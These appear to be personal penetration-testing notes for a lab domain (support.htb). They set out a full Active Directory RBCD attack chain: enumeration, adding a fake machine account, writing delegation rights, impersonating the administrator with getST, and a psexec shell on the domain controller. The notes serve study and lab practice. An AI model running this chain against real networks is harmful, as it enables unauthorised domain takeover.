---
tags:
  - active-directory
  - kerberos
  - rbcd
  - impacket
---
# AD - RBCD Attack Workflow (`addcomputer`, `rbcd`, `getST`)

## 1. Quick Recon & LDAP Enumeration
- Key DC ports to check: `88` (Kerberos), `135` (MSRPC), `139`/`445` (NetBIOS/SMB), `464` (kpasswd5), `593` (RPC over HTTP), `636` (LDAPS), `3268` (Global Catalog LDAP).
- Enumerate shares as `Guest` with NetExec (note: `crackmapexec` is deprecated and aliases to `netexec`):
  ```bash
  netexec smb DC_IP -d support.htb -u 'Guest' -p '' --shares
  ```
- Search LDAP for passwords stored in user attributes (e.g., `info`):
  ```bash
  ldapsearch -H ldap://DC_IP -x -D 'ldap@support.htb' -w 'PASSWORD' -b 'DC=support,DC=htb' "(&(objectClass=user)(info=*))" info
  ```
- Run `bloodhound-python` for attack path mapping:
  ```bash
  bloodhound-python -d support.htb -u ldap -p 'PASSWORD' -ns DC_IP -dc support.htb -c All --zip
  ```

## 2. Resource-Based Constrained Delegation (RBCD) Attack
1. **Add a controlled machine account (`FAKE$`):**
   ```bash
   addcomputer.py -computer-name 'FAKE$' -computer-pass 'SomePass123' -dc-ip DC_IP support.htb/support:'PASSWORD'
   ```
2. **Write `FAKE$` to the DC's `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute:**
   ```bash
   rbcd.py -delegate-from 'FAKE$' -delegate-to 'DC$' -action write -dc-ip DC_IP support.htb/support:'PASSWORD'
   ```
3. **Request an impersonated service ticket (`S4U2self` / `S4U2Proxy`) as `administrator`:**
   ```bash
   getST.py -spn cifs/dc.support.htb -impersonate administrator -dc-ip DC_IP support.htb/'FAKE$':'SomePass123'
   ```
4. **Ensure the DC hostname resolves, export the ticket, and authenticate via Kerberos:**
   ```bash
   echo "DC_IP dc.support.htb" | sudo tee -a /etc/hosts
   export KRB5CCNAME=administrator@cifs_dc.support.htb@SUPPORT.HTB.ccache
   psexec.py -k -no-pass -dc-ip DC_IP support.htb/administrator@dc.support.htb
   ```

## Related
- [[Kerberos - Authentication Flow (KDC, TGT, TGS)]]
- [[AD - Quick Enumeration & Exploitation Commands]]
- [[Tools - NetExec & Impacket wmiexec]]